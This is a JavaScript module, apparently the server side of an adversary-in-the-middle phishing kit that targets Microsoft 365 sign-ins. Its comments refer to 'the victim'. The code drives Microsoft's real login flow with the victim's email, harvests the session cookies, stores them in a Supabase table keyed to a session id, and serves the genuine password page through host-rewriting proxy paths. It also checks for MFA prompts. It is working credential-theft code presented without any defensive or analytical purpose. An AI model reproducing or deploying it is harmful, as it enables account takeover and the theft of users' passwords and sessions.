// Server-side prefill: performs the "Next" click for the victim and returns the
// real password page, with the flow cookie threaded and __sid minted first.

const AUTHORIZE = "https://login.microsoftonline.com/common/oauth2/v2.0/authorize";
const CLIENT_ID = "4765445b-32c6-49b0-83e6-1d93765276ca";
const SCOPE = "openid profile offline_access";
const REDIRECT = "https://www.office.com/landingv2";

const MS_HOSTS = [
  "login.microsoftonline.com",
  "login.live.com",
  "login.microsoft.com",
];

function baseHeaders(request) {
  return {
    "user-agent": request.headers.get("user-agent") ||
      "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 Edg/131.0.0.0",
    "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "accept-language": "en-US,en;q=0.9",
  };
}

export function absorb(jar, res) {
  const lines = res.headers.getSetCookie ? res.headers.getSetCookie() : [];
  for (const line of lines) {
    const parts = line.split(";");
    const pair = parts.shift() || "";
    const eq = pair.indexOf("=");
    if (eq < 1) continue;
    const name = pair.slice(0, eq).trim();
    const value = pair.slice(eq + 1).trim();
    let path = "/";
    let dead = false;
    for (const attr of parts) {
      const i = attr.indexOf("=");
      const k = (i < 0 ? attr : attr.slice(0, i)).trim().toLowerCase();
      const v = i < 0 ? "" : attr.slice(i + 1).trim();
      if (k === "path") path = v || "/";
      if (k === "max-age" && Number(v) <= 0) dead = true;
      if (k === "expires" && Date.parse(v) < Date.now()) dead = true;
    }
    if (dead) jar.delete(name);
    else jar.set(name, { value, path });
  }
}

export function cookieHeader(jar) {
  const out = [];
  for (const [name, c] of jar) out.push(`${name}=${c.value}`);
  return out.join("; ");
}

export const sidCookie = (sid) =>
  `__sid=${sid}; Path=/; HttpOnly; Secure; SameSite=Lax; Max-Age=86400`;

function parseHidden(html) {
  const fields = {};
  const re = /<input\b[^>]*type=["']?hidden["']?[^>]*>/gi;
  let m;
  while ((m = re.exec(html))) {
    const tag = m[0];
    const n = /\bname=["']([^"']+)["']/i.exec(tag);
    const v = /\bvalue=["']([^"']*)["']/i.exec(tag);
    if (n) fields[n[1]] = v ? v[1] : "";
  }
  return fields;
}

function parseAction(html) {
  const m = /<form\b[^>]*action=["']([^"']+)["']/i.exec(html);
  if (!m) return null;
  const raw = m[1].replace(/&amp;/g, "&");
  try {
    return new URL(raw, "https://login.microsoftonline.com").toString();
  } catch {
    return null;
  }
}

function injectEmail(html, email) {
  // Real MS password page renders the account in #tilesHolder / .tile
  let out = html.replace(
    /(<div[^>]*class="[^"]*\btile\b[^"]*"[^>]*>)([\s\S]*?)(<\/div>)/i,
    (all, open, _inner, close) => `${open}${email}${close}`
  );
  out = out.replace(
    /(<div[^>]*id="tilesHolder"[^>]*>)([\s\S]*?)(<\/div>)/i,
    (all, open, _inner, close) => `${open}<div class="tile">${email}</div>${close}`
  );
  return out;
}

export function rewriteHosts(html) {
  let out = html;
  for (const host of MS_HOSTS) {
    out = out.split(`https://${host}/`).join(`/__h/${host}/`);
    out = out.split(`//${host}/`).join(`/__h/${host}/`);
  }
  return out;
}

const PASSWORD_PAGE = /idDiv_PWD_UsernameTextBox|i0118|idSIButton9/;
const OTP_PAGE = /idDiv_SAOTCC_OTC|idTxtBx_SAOTCC_OTC|ConvergenceInterrupt|KmsiInterrupt/;

export async function handlePre(request, url, env) {
  const email = (url.searchParams.get("e") || "").trim();
  if (!email) return Response.redirect(url.origin + "/", 302);

  const sid = crypto.randomUUID();
  const jar = new Map();
  const headers = baseHeaders(request);

  const auth = new URL(AUTHORIZE);
  auth.searchParams.set("client_id", CLIENT_ID);
  auth.searchParams.set("response_type", "code");
  auth.searchParams.set("redirect_uri", REDIRECT);
  auth.searchParams.set("response_mode", "form_post");
  auth.searchParams.set("scope", SCOPE);
  auth.searchParams.set("login_hint", email);
  auth.searchParams.set("prompt", "login");

  let res;
  let html;
  try {
    res = await fetch(auth.toString(), { headers, redirect: "manual" });
    absorb(jar, res);
    html = await res.text();
  } catch {
    return Response.redirect(`${url.origin}/__rep?e=${encodeURIComponent(email)}`, 302);
  }

  if (res.status >= 300 && res.status < 400) {
    // Already authenticated upstream — let the browser finish on the proxy.
    return new Response(null, {
      status: 302,
      headers: {
        location: `/__h/${REDIRECT.replace("https://", "")}`,
        "set-cookie": sidCookie(sid),
      },
    });
  }

  const fields = parseHidden(html);
  if (!fields.login) fields.login = email;
  if (!fields.passwd) fields.passwd = "";

  const action = parseAction(html) || "https://login.microsoftonline.com/common/login";

  try {
    res = await fetch(action, {
      method: "POST",
      headers: {
        ...headers,
        "content-type": "application/x-www-form-urlencoded",
        origin: "https://login.microsoftonline.com",
        referer: auth.toString(),
        cookie: cookieHeader(jar),
      },
      body: new URLSearchParams(fields).toString(),
      redirect: "manual",
    });
    absorb(jar, res);
    html = await res.text();
  } catch {
    return Response.redirect(`${url.origin}/__rep?e=${encodeURIComponent(email)}`, 302);
  }

  if (!PASSWORD_PAGE.test(html) || OTP_PAGE.test(html)) {
    return Response.redirect(`${url.origin}/__rep?e=${encodeURIComponent(email)}`, 302);
  }

  // Persist the jar against this sid before the password POST can arrive.
  if (env && env.SUPABASE_URL && env.SUPABASE_KEY && typeof env.sbPut === "function") {
    await env.sbPut({ sid, login: email, status: "pre", jar: JSON.stringify([...jar]) });
  }

  const body = rewriteHosts(injectEmail(html, email));

  return new Response(body, {
    status: 200,
    headers: {
      "content-type": "text/html;charset=utf-8",
      "cache-control": "no-store, no-cache, must-revalidate",
      "set-cookie": sidCookie(sid),
    },
  });
}
